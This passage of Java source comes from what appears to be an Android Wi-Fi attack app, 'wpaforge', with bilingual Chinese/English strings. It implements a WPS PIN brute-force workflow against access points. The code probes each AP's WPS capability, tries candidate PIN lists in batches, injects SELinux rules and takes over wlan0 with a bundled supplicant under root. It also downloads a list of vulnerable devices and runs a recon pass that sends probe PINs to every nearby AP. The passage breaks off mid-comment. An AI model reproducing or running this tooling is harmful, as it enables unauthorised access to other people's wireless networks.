            // 2026-11-09 修复（回归）：自动选中后必须刷新按钮/断点行，
            // 否则按钮停留在"无目标"时的禁用态 → 用户点不动「开始」。
            refreshWpsButtons();
            renderWpsTargets();
        }
    }

    /**
     * 进度卡（1.9.106）：一句话状态 + 真实比例进度条 + 明细。
     *
     * <p>「剩下多久」必须给出来：65 条 × 8~30 秒是 9~32 分钟，
     * 不给预计时间的话用户不知道要不要守着手机。
     */
    private void refreshWpsProgress() {
        if (wpsStatusLine == null) return;
        final boolean zh = zhUi();
        final io.github.wlmosv_png.wpaforge.wps.WpsEngine.Session s = wpsSession;
        final int total = wpsPlanCount;
        final int done = s == null ? 0 : s.tried;

        if (s == null || wpsTaskMgr().isIdle()) {
            wpsStatusLine.setText(L.s("尚未开始", "Not started"));
            wpsStatusLine.setTextColor(TEXT);
            if (wpsProgressBar != null) wpsProgressBar.setVisibility(View.GONE);
            if (wpsProgressLine != null) {
                wpsProgressLine.setText(L.s(
                        "点「开始尝试」：先接管 Wi-Fi → 读一次目标能力 → 按计划逐条试。",
                        "Tap Start: take over Wi-Fi, read the target capability, then run the plan."));
            }
            renderWpsSummary();
            renderWpsEngineLine();
            return;
        }

        // ── 状态行：当前判定 + 命中 PIN（命中才显示）
        final String verdictTxt = io.github.wlmosv_png.wpaforge.wps.WpsEngine
                .verdictText(s.verdict, zh);
        if (io.github.wlmosv_png.wpaforge.wps.WpsEngine.V_HIT.equals(s.verdict)
                && s.hitPin != null) {
            /* 命中也不伪装成「破解成功」：附可信等级（多数现场只到「待验证」）。 */
            final String lvl = io.github.wlmosv_png.wpaforge.wps.WpsHitJudge.levelField(s);
            wpsStatusLine.setText(L.s(
                    "命中 " + s.hitPin + " · 可信等级：" + io.github.wlmosv_png.wpaforge.wps
                            .WpsHitJudge.levelText(lvl, true),
                    "hit " + s.hitPin + " · confidence: " + io.github.wlmosv_png.wpaforge.wps
                            .WpsHitJudge.levelText(lvl, false)));
            wpsStatusLine.setTextColor(OK_GREEN);
        } else if (wpsPauseRemainSec > 0 && wpsBackoff != null) {
            // 退避中：必须看得出「它没死，是在等」
            wpsStatusLine.setText(verdictTxt + " · " + wpsBackoff.waitText(wpsPauseRemainSec, zh));
            wpsStatusLine.setTextColor(ACCENT);
        } else {
            wpsStatusLine.setText(verdictTxt);
            wpsStatusLine.setTextColor(TEXT);
        }

        // ── 进度条：真实比例（不猜像素、不做假动画）
        if (wpsProgressBar != null) {
            if (total > 0) {
                wpsProgressBar.setVisibility(View.VISIBLE);
                wpsProgressBar.setProgress(Math.min(1000, done * 1000 / total));
            } else {
                wpsProgressBar.setVisibility(View.GONE);
            }
        }

        // ── 明细
        StringBuilder sb = new StringBuilder();
        sb.append(L.s("已试 ", "tried ")).append(done);
        if (total > 0) sb.append(" / ").append(total);
        final double rate = io.github.wlmosv_png.wpaforge.wps.WpsEngine.ratePerMin(s);
        if (rate > 0) {
            sb.append("  ·  ")
                    .append(String.format(java.util.Locale.US, "%.1f", rate))
                    .append(L.s(" 条/分", " /min"));
        }
        sb.append(L.s("  · 平均 ", "  · avg ")).append(s.avgMs()).append("ms");
        if (s.totalMs > 0) {
            sb.append(L.s("  · 已用 ", "  · elapsed "))
                    .append(io.github.wlmosv_png.wpaforge.wps.WpsEngine.human(s.totalMs));
        }
        if (total > done && done > 0 && s.totalMs > 0) {
            final long per = s.totalMs / done;
            sb.append(L.s("  · 剩余约 ", "  · eta "))
                    .append(io.github.wlmosv_png.wpaforge.wps.WpsEngine
                            .human(per * (total - done)));
        }
        if (s.lastPin != null && !s.lastPin.isEmpty()) {
            sb.append('\n').append(L.s("最近：", "last: ")).append(s.lastPin).append(' ')
                    .append(s.lastResult == null || s.lastResult.isEmpty()
                            ? "?" : s.lastResult);
        }
        /* AP 能力声明 ≠ 命中：前者是 AP 自报的 WSC 能力，后者才是协议验证。
         * 两件事始终分开写，避免把「能力」读成「打下来了」。 */
        if (s.precheckMethods != null && !s.precheckMethods.isEmpty()) {
            sb.append('\n').append(L.s("AP 能力声明：", "AP declares: "))
                    .append(s.precheck).append(' ').append(s.precheckMethods)
                    .append(L.s("（≠命中）", " (not a hit)"));
        }
        if (s.suspectCount > 0 || s.notTargetCount > 0) {
            sb.append('\n').append(L.s("疑似命中（证据不足，不判命中）", "suspect (weak evidence) "))
                    .append(s.suspectCount)
                    .append(L.s(" 条", ""))
                    .append(L.s("  · 异常/他网连接 ", "  · abnormal/other "))
                    .append(s.notTargetCount);
        }
        if (io.github.wlmosv_png.wpaforge.wps.WpsEngine.V_HIT.equals(s.verdict)) {
            sb.append('\n')
                    .append(io.github.wlmosv_png.wpaforge.wps.WpsEngine.evidenceSummary(s));
        }
        wpsProgressLine.setText(sb.toString());

        renderWpsSummary();
        renderWpsPlanCard();      // 结论带里的 n/total 要跟着进度走
        wpsRunSelftest();
    }

    private void startWps() {
        if (wpsTaskMgr().isRunning()) return;
        if (wpsTargetMgr.selected() == null) {
            // 用户反馈的「想继续却每次都弹提示」就是这句话：盘上有断点、
            // 但目标列表是内存对象（重启即空），于是每次点「继续」都被拦。
            // 现在把「断点属于谁、现在还缺什么」一并说清楚。
            Toast.makeText(this, L.s("请先扫描并选择目标", "Scan and pick a target first"),
                    Toast.LENGTH_LONG).show();
            return;
        }
        /* 计划闸门（1.9.106）：AP 明确不收外部 PIN / 没有可用 PIN 来源 → 不启动。
         *
         * 旧版这里是「先弹一次提示、再点一次强制运行」。强制运行的实际结果是：
         * 用户对着一个必然失败的 AP 等十几分钟，然后看到「未命中」。
         * 现在直接拒，并把理由说清 —— 这才是省时间。
         */
        final io.github.wlmosv_png.wpaforge.wps.WpsPlan.Plan plan =
                wpsCurrentPlan(wpsTargetMgr.selected());
        if (plan == null || !plan.runnable || plan.totalCount <= 0) {
            final String why = plan == null
                    ? L.s("没有可执行的计划", "no runnable plan")
                    : plan.headline(zhUi());
            wpsLogAt(io.github.wlmosv_png.wpaforge.wps.WpsLogManager.Level.WARN,
                    L.s("[拒绝] " + why, "[refused] " + why));
            io.github.wlmosv_png.wpaforge.ui.NetDialog refuse =
                    new io.github.wlmosv_png.wpaforge.ui.NetDialog(this,
                            L.s("这个目标打不了", "Cannot attack this target"), why);
            refuse.setPositive(L.s("知道了", "OK"), null);
            refuse.show();
            return;
        }
        /* 接管模式：本机系统 supplicant 的 WPS 命令被厂商裁掉了
         * （WPS_CANCEL / DISCONNECT / SCAN 全回 UNKNOWN COMMAND，logcat 里 0 条 WPS 日志），
         * 不接管就既发不出正确流程、也读不到协议事实。
         * 这里**自动启用**（不写盘），并把「会断网」说在前面。 */
        if (!wpsTakeoverEnabled
                && io.github.wlmosv_png.wpaforge.wps.WpsNative.canTakeOver(this)) {
            wpsTakeoverEnabled = true;
            wpsLogAt(io.github.wlmosv_png.wpaforge.wps.WpsLogManager.Level.INFO,
                    L.s("[接管] 自动启用：本机 supplicant 的 WPS 命令被裁剪，不接管收不到协议消息；"
                                    + "开始后会短暂断网，结束自动恢复。",
                            "[takeover] auto-enabled: this device's supplicant has its WPS "
                                    + "commands trimmed; Wi-Fi drops briefly and is restored after."));
        }
        doStartWps();
    }

    /** 真正启动（拆半确认通过后 / 非拆半直接走这里）。 */
    private void doStartWps() {
        wpsTaskMgr().beginRun();
        wpsStrategyNoData = false;
        wpsCancel = false;
        wpsBackoffReset();
        wpsLogMgr.clear();
        wpsSession = new io.github.wlmosv_png.wpaforge.wps.WpsEngine.Session();
        renderWpsProtoCard("", 0, 0, false, false, false, -1, -1);   // 新任务：仪表盘归零
        /* 2026-12-03（全链路仿真）：把用户选中的目标写进 Session。
         *
         * 为什么必须在这里写：App 侧的证据复核需要一个**独立于 helper** 的
         * 目标真值。否则复核只能拿 helper 回传的 TSSID 当目标，
         * 等于让 helper 自己证明自己 —— 它连到别的网络也能「自洽」通过。 */
        wpsSession.taskTargetSsid = wpsTargetSsidForMatch();
        wpsSession.taskTargetBssid = wpsTargetMgr.selected().bssid;
        // 台账：开新任务（新任务不覆盖旧任务；命中记录永久保留）
        wpsTaskStart(wpsTargetMgr.selected().bssid, wpsTargetSsidForMatch(), wpsMode);
        refreshWpsButtons();
        renderWpsTargets();
        refreshWpsProgress();
        final String bssid = wpsTargetMgr.selected().bssid;
        new Thread(() -> runWpsAttack(bssid), "wps-attack").start();
    }

    private void stopWps() {
        if (!wpsTaskMgr().isActive()) {
            Toast.makeText(this, L.s("没有正在运行的任务", "No running task"),
                    Toast.LENGTH_SHORT).show();
            return;
        }
        if (!wpsTaskMgr().requestStop()) return;    // 已在停止中：重复点击直接忽略
        wpsCancel = true;                     // 唯一停止信号：执行线程每步都查它
        wpsLog(L.s("[停止] 请求已发出（状态 → STOPPING）；完成当前这一轮后收工，进度已存档。",
                "[stop] requested (state -> STOPPING); finishing current try, progress saved."));
        refreshWpsButtons();                  // 立即反馈「停止中…」
        refreshWpsProgress();
    }

    private void runWpsAttack(String bssid) {
        wpsFailReason = null;
        try {
            wpsLog(L.s("[i] 注入权限规则…", "[i] injecting rules…"));
            io.github.wlmosv_png.wpaforge.wps.WpsController.injectSelinux(this);
            wpsLog(L.s("[i] 暂停自动重连…", "[i] pausing auto-join…"));
            io.github.wlmosv_png.wpaforge.wps.WpsController.setAutojoin(this, false);
            wpsAutojoinMarkLimited();

            /* ---- 1.9.103：接管模式 ----
             *
             * 系统 supplicant 被厂商裁剪（WPS_CANCEL/DISCONNECT/SCAN 全回
             * UNKNOWN COMMAND，logcat 里 0 条 WPS 日志），WPS 在这台机器上
             * 根本没法工作。接管模式用自带 supplicant 独占 wlan0，代价是
             * **这期间没有网络**，所以：先明说，失败就干净退出，结束时必定恢复。
             */
            wpsTakeoverUsed = false;
            if (wpsTakeoverEnabled) {
                if (!io.github.wlmosv_png.wpaforge.wps.WpsNative.canTakeOver(this)) {
                    wpsLog(L.s("[接管] 不可用：需要 root + arm64 + 资源就绪",
                            "[takeover] unavailable: needs root + arm64 + assets"));
                    wpsFailReason = L.s("接管模式不可用", "takeover unavailable");
                    return;
                }
                wpsLog(L.s("[接管] 暂停系统 Wi-Fi，改用自带 supplicant…",
                        "[takeover] pausing system Wi-Fi, starting bundled supplicant…"));
                final boolean ok = io.github.wlmosv_png.wpaforge.wps.WpsNative.start(this);
                if (!ok) {
                    io.github.wlmosv_png.wpaforge.wps.WpsNative.State ts =
                            io.github.wlmosv_png.wpaforge.wps.WpsNative.state();
                    wpsLog(L.s("[接管] 失败：" + ts.lastError + "（已恢复网络）",
                            "[takeover] failed: " + ts.lastError + " (network restored)"));
                    wpsFailReason = L.s("接管失败：" + ts.lastError,
                            "takeover failed: " + ts.lastError);
                    return;
                }
                wpsTakeoverUsed = true;
                wpsLog(L.s("[接管] 就绪。本机协议日志：" + io.github.wlmosv_png.wpaforge.wps
                                .WpsNative.logFile(),
                        "[takeover] ready. protocol log: " + io.github.wlmosv_png.wpaforge.wps
                                .WpsNative.logFile()));
                wpsLog(L.s("[接管] 注意：这段时间没有网络，结束会自动恢复。",
                        "[takeover] note: no network during the run; it is restored on exit."));
            }

            // 先把「这个 AP 收不收 PIN」问清楚。AP 自己宣告的 WSC 配置方法
            // 就能决定 PIN 攻击有没有意义，不该靠盲跑 8×20 秒去试。
            wpsLog(L.s("[i] 读取 AP 的 WPS 能力…", "[i] reading AP WPS capability…"));
            io.github.wlmosv_png.wpaforge.wps.WpsController.Info wi =
                    io.github.wlmosv_png.wpaforge.wps.WpsController.info(this, bssid);
            io.github.wlmosv_png.wpaforge.wps.WpsEngine.precheck(wpsSession, wi);
            // 2026-11-09 架构升级：双通道能力检测（通道 A=root BSS；通道 B=本地 IE 解析）
            io.github.wlmosv_png.wpaforge.wps.WpsCapabilityManager.Channel chA =
                    io.github.wlmosv_png.wpaforge.wps.WpsCapabilityManager.root(
                            bssid, wi.mask, -1, -1, wi.locked ? 1 : 0, wi.device, "", 
                            System.currentTimeMillis());
            io.github.wlmosv_png.wpaforge.wps.WpsIeParser.Result ie =
                    io.github.wlmosv_png.wpaforge.wps.WpsIeParser.parseIeHex(wi.ieHex);
            io.github.wlmosv_png.wpaforge.wps.WpsCapabilityManager.Channel chB =
                    io.github.wlmosv_png.wpaforge.wps.WpsCapabilityManager.localIe(
                            bssid, ie, wi.ieHex, System.currentTimeMillis());
            io.github.wlmosv_png.wpaforge.wps.WpsCapabilityManager.Capability cap =
                    io.github.wlmosv_png.wpaforge.wps.WpsCapabilityManager
                            .combine(bssid, System.currentTimeMillis(), chA, chB);
            final io.github.wlmosv_png.wpaforge.wps.WpsCapabilityManager.Capability fcap = cap;
            wpsCapByBssid.put(bssid, cap);          // 唯一来源：写入缓存，标签/门面都读它
            runOnUiThread(() -> setWpsCapTag(wpsUiStateOf(fcap.verdict)));
            wpsLog(L.s("[能力] 双通道合并 → " + cap.verdict + "（" + cap.primarySource + "）：" + cap.reason,
                    "[cap] dual-channel -> " + cap.verdict + " (" + cap.primarySource + "): " + cap.reason));
            if (!cap.issues.isEmpty()) {
                wpsLog("[cap] issues: " + cap.issueSummary());
            }
            // 2026-11-09：能力未知时明确交底 —— 不要把"没判定出来"留给用户去误解
            if (!io.github.wlmosv_png.wpaforge.wps.WpsCapabilityManager.V_PIN_OK.equals(cap.verdict)
                    && !io.github.wlmosv_png.wpaforge.wps.WpsCapabilityManager.V_NO_PIN.equals(cap.verdict)
                    && !io.github.wlmosv_png.wpaforge.wps.WpsCapabilityManager.V_LOCKED.equals(cap.verdict)) {
                wpsLog(L.s("[能力] 未能判定（" + cap.verdict + "）→ 以实际尝试为准；"
                                + "若后续全部无响应，结论是「目标未进入配对窗口」，不是「PIN 错误」。",
                        "[cap] undetermined (" + cap.verdict + ") -> rely on real attempts; "
                                + "if everything is no-response, the conclusion is "
                                + "'target not in pairing window', NOT 'wrong PIN'."));
            }
            boolean zhCap = L.s("a", "b").equals("a");
            // 通道 A 的**原始读取结果**（不再冒充最终结论；最终结论在下面的双通道合并）
            wpsLog(L.s("[能力] 通道A(root) read=" + (wi.readOk ? "OK" : "FAILED")
                            + "  raw_verdict=" + wi.verdict,
                    "[cap] channelA(root) read=" + (wi.readOk ? "OK" : "FAILED")
                            + "  raw_verdict=" + wi.verdict)
                    + (wi.methods.isEmpty() ? "" : "  config_methods=" + wi.methods)
                    + (wi.locked ? "  locked=1" : "")
                    + (wi.device.isEmpty() ? "" : "  device=" + wi.device));
            if (io.github.wlmosv_png.wpaforge.wps.WpsEngine.presetTerminal(wpsSession)) {
                // 走到这里说明用户已经二次确认过：尊重选择，退回运行时兜底
                wpsLog(L.s("[!] 该目标已被判打不动，按你的要求强制运行（只留运行时判定）。",
                        "[!] Target judged hopeless - forcing as requested (runtime verdict only)."));
                wpsSession.forced = true;
                wpsSession.verdict = io.github.wlmosv_png.wpaforge.wps.WpsEngine.V_RUNNING;
            }

            /* ---- 执行：按计划逐条走（1.9.106）----
             *
             * 旧版按「用户选的单一策略」跑，于是界面说「依次试厂商 → 弱 PIN」时
             * 实际只跑了其中一条。现在执行链直接吃 WpsPlan 的输出 ——
             * 界面显示与真正执行的**是同一份计划**（{@link #wpsCurrentPlan}）。
             */
            final io.github.wlmosv_png.wpaforge.wps.WpsPlan.Plan plan =
                    wpsCurrentPlan(wpsTargetMgr.selected());
            wpsLogAt(io.github.wlmosv_png.wpaforge.wps.WpsLogManager.Level.INFO,
                    L.s("[计划] " + plan.headlineZh, "[plan] " + plan.headlineEn));
            if (plan.steps.isEmpty()) wpsStrategyNoData = true;
            int stepNo = 0;
            for (io.github.wlmosv_png.wpaforge.wps.WpsPlan.Step st : plan.steps) {
                if (wpsCancel) break;
                if (io.github.wlmosv_png.wpaforge.wps.WpsEngine.shouldStop(wpsSession)) break;
                stepNo++;
                final java.util.List<String> pins =
                        io.github.wlmosv_png.wpaforge.wps.WpsStrategyManager
                                .candidates(wpsModeOfPlanKind(st.kind), bssid, getFilesDir());
                wpsLog(L.s("[步骤 " + stepNo + "] " + st.labelZh + "：" + pins.size() + " 条",
                        "[step " + stepNo + "] " + st.labelEn + ": " + pins.size()));
                if (pins.isEmpty()) continue;
                for (int i = 0; i < pins.size() && !wpsCancel; i += WPS_WEAK_CHUNK) {
                    if (io.github.wlmosv_png.wpaforge.wps.WpsEngine.shouldStop(wpsSession)) break;
                    final int end = Math.min(pins.size(), i + WPS_WEAK_CHUNK);
                    runWpsBatch(pins.subList(i, end));
                }
            }
        } catch (Throwable t) {
            wpsLog("[err] " + t);
            wpsFailReason = String.valueOf(t);
        } finally {
            /* ---- 1.9.103：**恢复网络永远是第一件事** ----
             *
             * 无论正常结束、异常、还是被停止，只要本轮接管过，就必须恢复。
             * 放在 finally 的最前面，且包在 try/catch 里 —— 后面任何一步出错
             * 都不能阻止网络回来。WpsNative.stop 自身是幂等的，
             * 重复调用无害。 */
            if (wpsTakeoverUsed) {
                try {
                    wpsLog(L.s("[接管] 恢复系统 Wi-Fi…", "[takeover] restoring system Wi-Fi…"));
                    io.github.wlmosv_png.wpaforge.wps.WpsNative.stop(this);
                    wpsLog(L.s("[接管] 已恢复（Wi-Fi 开关已开，等系统重连）",
                            "[takeover] restored (Wi-Fi enabled, waiting for reconnect)"));
                } catch (Throwable t) {
                    wpsLog("[接管] 恢复异常：" + t);
                }
                wpsTakeoverUsed = false;
            }
            try {
                io.github.wlmosv_png.wpaforge.wps.WpsController.setAutojoin(this, true);
                wpsAutojoinClearLimited();
                wpsLog(L.s("[i] 已恢复自动重连", "[i] auto-join restored"));
            } catch (Throwable ignored) {
            }
            // 结构化：任务收尾 —— 耗时 / 最终状态 / 证据等级 / 停止完成
            wpsLog(L.s("[停止] 执行线程已退出，任务收尾", "[stop] worker exited, finalizing"));
            // 2026-11-09（P0-3）：线程退出必须落到明确的终态 ——
            // 用户停止 → STOPPED（**不是失败、不是 PIN 错**）；异常 → FAILED；其余 → COMPLETED
            int wpsTerminal = wpsFailReason != null
                    ? io.github.wlmosv_png.wpaforge.wps.WpsRunState.FAILED
                    : (wpsCancel ? io.github.wlmosv_png.wpaforge.wps.WpsRunState.STOPPED
                                 : io.github.wlmosv_png.wpaforge.wps.WpsRunState.COMPLETED);
            wpsTaskMgr().workerExited(wpsTerminal);
            // 台账收尾：区分命中 / 用户暂停 / 异常 / 候选跑完（终止原因必须落账）
            if (wpsFailReason != null) {
                wpsTaskFinish(io.github.wlmosv_png.wpaforge.wps.WpsLedger.ST_FAILED,
                        L.s("异常终止：" + wpsFailReason, "failed: " + wpsFailReason));
            } else if (wpsSession != null && io.github.wlmosv_png.wpaforge.wps.WpsEngine
                    .V_HIT.equals(wpsSession.verdict)) {
                wpsTaskFinish(io.github.wlmosv_png.wpaforge.wps.WpsLedger.ST_DONE,
                        L.s("命中，已收工", "hit - stopped"));
            } else if (wpsCancel) {
                wpsTaskFinish(io.github.wlmosv_png.wpaforge.wps.WpsLedger.ST_PAUSED,
                        L.s("用户暂停（进度已存档）", "paused by user"));
            } else {
                wpsTaskFinish(io.github.wlmosv_png.wpaforge.wps.WpsLedger.ST_DONE,
                        L.s("候选跑完", "candidates exhausted"));
            }
            // 2026-11-09（P0-3）：最终日志**同时**输出三个正交维度 ——
            //   执行状态（任务层面：STOPPED/COMPLETED/FAILED）
            //   判定结果（目标层面：HIT/RUNNING/NO_PIN/…）
            //   证据等级（可信度：已确认/待验证/未确认）
            String execLabel = wpsTaskMgr().state().label();
            if (wpsSession != null) {
                String lvl = io.github.wlmosv_png.wpaforge.wps.WpsHitJudge.levelField(wpsSession);
                wpsLog(L.s("[结果] 执行状态=" + execLabel
                                + " | 判定=" + wpsSession.verdict
                                + " | 证据等级=" + io.github.wlmosv_png.wpaforge.wps.WpsHitJudge
                                        .levelText(lvl, zhUi())
                                + ("STOPPED".equals(execLabel) ? "（用户停止，非失败）" : ""),
                        "[result] exec=" + execLabel
                                + " | verdict=" + wpsSession.verdict
                                + " | level=" + io.github.wlmosv_png.wpaforge.wps.WpsHitJudge
                                        .levelText(lvl, false)
                                + ("STOPPED".equals(execLabel) ? " (user-stopped, not failure)" : "")));
            } else {
                wpsLog(L.s("[结果] 执行状态=" + execLabel + " | 判定=（无会话）",
                        "[result] exec=" + execLabel + " | verdict=(no session)"));
            }
            // 人话结论：明确"不可验证"与"不可攻击/PIN 错"的区别
            if (wpsStrategyNoData) {
                wpsLog(L.s("[结论] 策略无数据，未发起任何尝试 → 结果未知（不是失败，也不是 PIN 错）",
                        "[conclusion] strategy had no data; no attempt made -> unknown "
                                + "(not a failure, not a wrong PIN)"));
            } else if (wpsSession != null) {
                wpsLog(L.s("[结论] " + io.github.wlmosv_png.wpaforge.wps.WpsEngine
                                .verdictText(wpsSession.verdict, zhUi()),
                        "[conclusion] " + io.github.wlmosv_png.wpaforge.wps.WpsEngine
                                .verdictText(wpsSession.verdict, false)));
            }
            runOnUiThread(() -> {
                refreshWpsButtons();
                renderWpsTargets();
                refreshWpsProgress();
            });
        }
    }

    /**
     * 手动添加目标 BSSID。
     *
     * 为什么需要：同一个 SSID 下可能有多个 BSSID，行为完全不同（实测 CMCC-6339 的
     * ...2b 关联 5.8 秒可打，...2c 完全无响应）。而弱信号那个常常一轮扫不到，
     * 结果体检名单里出现的是同名的另一个不可打接口 —— 越测越没结果。
     */
    private void showAddTargetDialog() {
        final EditText in = new EditText(this);
        in.setInputType(android.text.InputType.TYPE_CLASS_TEXT);
        in.setHint(L.s("AA:BB:CC:DD:EE:FF", "AA:BB:CC:DD:EE:FF"));
        io.github.wlmosv_png.wpaforge.ui.NetDialog addDlg = new io.github.wlmosv_png.wpaforge.ui.NetDialog(this,
                L.s("手动添加目标 BSSID", "Add target BSSID"),
                L.s("同名 SSID 可能有多个 BSSID，行为完全不同；"
                        + "弱信号那个常常扫不到，用这个直接指定。",
                        "Same SSID may map to several BSSIDs with different behaviour."));
        addDlg.addView(in);
        addDlg.setPositive(L.s("添加并查能力", "Add & probe"), nd -> {
                    final String b = in.getText().toString().trim().toLowerCase();
                    if (!b.matches("[0-9a-f]{2}(:[0-9a-f]{2}){5}")) {
                        Toast.makeText(this, L.s("格式不对，要 AA:BB:CC:DD:EE:FF",
                                "Bad format, need AA:BB:CC:DD:EE:FF"), Toast.LENGTH_SHORT).show();
                        return;
                    }
                    new Thread(() -> {
                        io.github.wlmosv_png.wpaforge.wps.WpsController.Info info =
                                io.github.wlmosv_png.wpaforge.wps.WpsController.info(this, b);
                        runOnUiThread(() -> {
                            io.github.wlmosv_png.wpaforge.wps.WpsController.Target t =
                                    new io.github.wlmosv_png.wpaforge.wps.WpsController.Target();
                            t.bssid = b;
                            t.ssid = info.ssid.isEmpty() ? "(手动)" : info.ssid;
                            t.wpsVerdict = info.verdict;   // 保留原始字段（诊断用），但不再驱动 UI
                            // 能力结论统一写入缓存（单一来源）
                            io.github.wlmosv_png.wpaforge.wps.WpsCapabilityManager.Channel aA =
                                    io.github.wlmosv_png.wpaforge.wps.WpsCapabilityManager.root(
                                            b, info.mask, -1, -1, info.locked ? 1 : 0, info.device,
                                            "", System.currentTimeMillis());
                            io.github.wlmosv_png.wpaforge.wps.WpsCapabilityManager.Channel aB =
                                    io.github.wlmosv_png.wpaforge.wps.WpsCapabilityManager.localIe(
                                            b, io.github.wlmosv_png.wpaforge.wps.WpsIeParser
                                                    .parseIeHex(info.ieHex),
                                            info.ieHex, System.currentTimeMillis());
                            wpsCapByBssid.put(b, io.github.wlmosv_png.wpaforge.wps.WpsCapabilityManager
                                    .combine(b, System.currentTimeMillis(), aA, aB));
                            t.wpsMethods = info.methods;
                            t.wpsDevice = info.device;
                            t.pairingWindow = info.pairingWindow;
                            t.devPwdId = info.devPwdId;
                            loadVulnList();
                            t.vuln = io.github.wlmosv_png.wpaforge.wps.VulnWsc.match(info.device, vulnEntries);
                            boolean dup = false;
                            for (io.github.wlmosv_png.wpaforge.wps.WpsController.Target x : wpsTargetMgr.targets()) {
                                if (x.bssid.equalsIgnoreCase(b)) dup = true;
                            }
                            if (!dup) wpsTargetMgr.targets().add(0, t);
                            wpsTargetMgr.select(t);
                            wpsWarnedBssid = null;
                            refreshWpsPickedMeta();
                            renderWpsTargets();
                            /* 1.9.106 自测发现：手动添加只更新了目标卡，
                             * 结论带还写着「先选一个目标」、计划还是空的、
                             * 「开始」还是禁用态 —— 三处都没刷新。 */
                            refreshWpsButtons();
                            renderWpsPlanCard();
                            renderWpsSummary();
                            io.github.wlmosv_png.wpaforge.wps.WpsCapabilityManager.Capability ac =
                                    wpsCapabilityOf(t);
                            Toast.makeText(this, L.s("已添加："
                                            + io.github.wlmosv_png.wpaforge.wps.WpsUiKit
                                                    .capVerdictText(ac == null ? "" : ac.verdict, true),
                                    "Added: " + io.github.wlmosv_png.wpaforge.wps.WpsUiKit
                                            .capVerdictText(ac == null ? "" : ac.verdict, false)),
                                    Toast.LENGTH_LONG).show();
                        });
                    }, "wps-add-target").start();
        });
        addDlg.setNegative(L.s("取消", "Cancel"), null);
        addDlg.show();
    }

    // ---------------- 已知可打（Pixie）名单 ----------------

    /** 界面语言：与全站一致的单点判断。 */
    private static boolean zhUi() {
        return L.s("a", "b").equals("a");
    }

    /** 读名单（VulnWscStore 自带进程内缓存；读不到就是空表，不抛）。 */
    private void loadVulnList() {
        vulnListExists = io.github.wlmosv_png.wpaforge.wps.VulnWscStore.exists(this);
        vulnEntries = io.github.wlmosv_png.wpaforge.wps.VulnWscStore.load(this);
    }

    /** 用当前名单重算所有目标的标记。设备名为空的不判 —— 读不到就不标。 */
    private void matchAllTargets() {
        for (io.github.wlmosv_png.wpaforge.wps.WpsController.Target t : wpsTargetMgr.targets()) {
            t.vuln = t.wpsDevice.isEmpty() ? null
                    : io.github.wlmosv_png.wpaforge.wps.VulnWsc.match(t.wpsDevice, vulnEntries);
        }
    }

    /** 名单按钮文案 + 诊断行。数字全部来自实测：名单条数、目标数、读到设备名的个数、命中个数。 */
    private void refreshVulnUi() {
        if (vulnEntries == null && !vulnBusy) loadVulnList();
        int entries = vulnEntries == null ? 0 : vulnEntries.size();
        if (wpsVulnBtn != null) {
            wpsVulnBtn.setText(io.github.wlmosv_png.wpaforge.wps.VulnUi
                    .listButton(vulnListExists, entries, vulnBusy, zhUi()));
            wpsVulnBtn.setEnabled(!vulnBusy);
        }
        if (wpsVulnDiag == null) return;
        int named = 0, hits = 0;
        for (io.github.wlmosv_png.wpaforge.wps.WpsController.Target t : wpsTargetMgr.targets()) {
            if (!t.wpsDevice.isEmpty()) named++;
            if (t.vuln != null) hits++;
        }
        io.github.wlmosv_png.wpaforge.wps.VulnUi.Diag d = io.github.wlmosv_png.wpaforge.wps.VulnUi.diagnose(
                vulnListExists, entries, wpsTargetMgr.targets().size(), named, hits,
                wpsCtrlOk == 1, zhUi());
        wpsVulnDiag.setText(d.text);
        wpsVulnDiag.setTextColor(d.action ? DANGER : AmberTheme.TEXT_DIM);
    }

    /** 下载/更新名单。阻塞式网络调用放子线程，回来再刷界面。 */
    private void downloadVulnList() {
        if (vulnBusy) return;
        vulnBusy = true;
        refreshVulnUi();
        new Thread(() -> {
            io.github.wlmosv_png.wpaforge.wps.VulnWscStore.Result r = io.github.wlmosv_png.wpaforge.wps.VulnWscStore.update(this);
            runOnUiThread(() -> {
                vulnBusy = false;
                loadVulnList();
                matchAllTargets();
                refreshVulnUi();
                renderWpsTargets();
                Toast.makeText(this, r.ok
                        ? L.s("名单已更新：" + r.entries + " 条",
                              "List updated: " + r.entries + " entries")
                        : L.s("名单下载失败：" + r.message,
                              "List download failed: " + r.message),
                        Toast.LENGTH_LONG).show();
            });
        }, "vuln-list").start();
    }

    /** 体检范围按钮的文案。 */
    private void refreshReconScope() {
        if (wpsReconAllBtn == null) return;
        wpsReconAllBtn.setText(wpsReconAll
                ? L.s("体检范围：全部目标（含「不收外部 PIN」的）",
                      "Recon scope: ALL targets")
                : L.s("体检范围：跳过「不收外部 PIN」的（实测那批打不动）",
                      "Recon scope: skip NO-PIN targets"));
    }

    private static final int WPS_RECON_TRY_SEC = 20;
    /**
     * 体检每个目标采样几次。
     * 实测：同一个 AP 三次测量能给出 11.8s / 0ms / 5.3s 三种结果 ——
     * AP 的 WPS 响应是间歇的，单次测量根本定不了性，必须多采几次取最好。
     */
    private static final int WPS_RECON_TRIES = 3;

    /**
     * 目标体检：对每个 WPS AP 各发一次探测 PIN，判断它到底会不会跟我们做 WPS。
     *
     * 这是「不盲跑」的核心：开 WPS ≠ 接受外部 PIN。只有关联能维持 1.5 秒以上
     * （说明真的在跑 EAP-WSC 交换）的目标才值得投入几十小时。
     */
    private void doWpsRecon() {
        if (wpsTaskMgr().isRunning()) {
            Toast.makeText(this, L.s("任务运行中，请先停止", "Task running - stop first"),
                    Toast.LENGTH_SHORT).show();
            return;
        }
        if (wpsTargetMgr.targets().isEmpty()) {
            Toast.makeText(this, L.s("请先扫描目标", "Scan targets first"),
                    Toast.LENGTH_SHORT).show();
            return;
        }
        wpsTaskMgr().beginRun();
        wpsCancel = false;
        wpsBackoffReset();
        wpsLogMgr.clear();
        refreshWpsButtons();
        renderWpsTargets();
        new Thread(this::runWpsRecon, "wps-recon").start();
    }

    private void runWpsRecon() {
        try {
            wpsLog(L.s("[i] 目标体检开始：每个 AP 发 " + WPS_RECON_TRIES
                            + " 次 00000000，取最好的一次（AP 的 WPS 响应是间歇的）。",
                    "[i] Recon started: " + WPS_RECON_TRIES + " probe PINs per AP, best of."));
            wpsLog(L.s("[i] 判据：关联 ≥1.5 秒 = 真的在做 WPS（可打）；几百毫秒 = 关联即断。",
                    "[i] Rule: assoc >= 1.5s means real WPS exchange."));
            io.github.wlmosv_png.wpaforge.wps.WpsController.injectSelinux(this);
            io.github.wlmosv_png.wpaforge.wps.WpsController.setAutojoin(this, false);
            /*
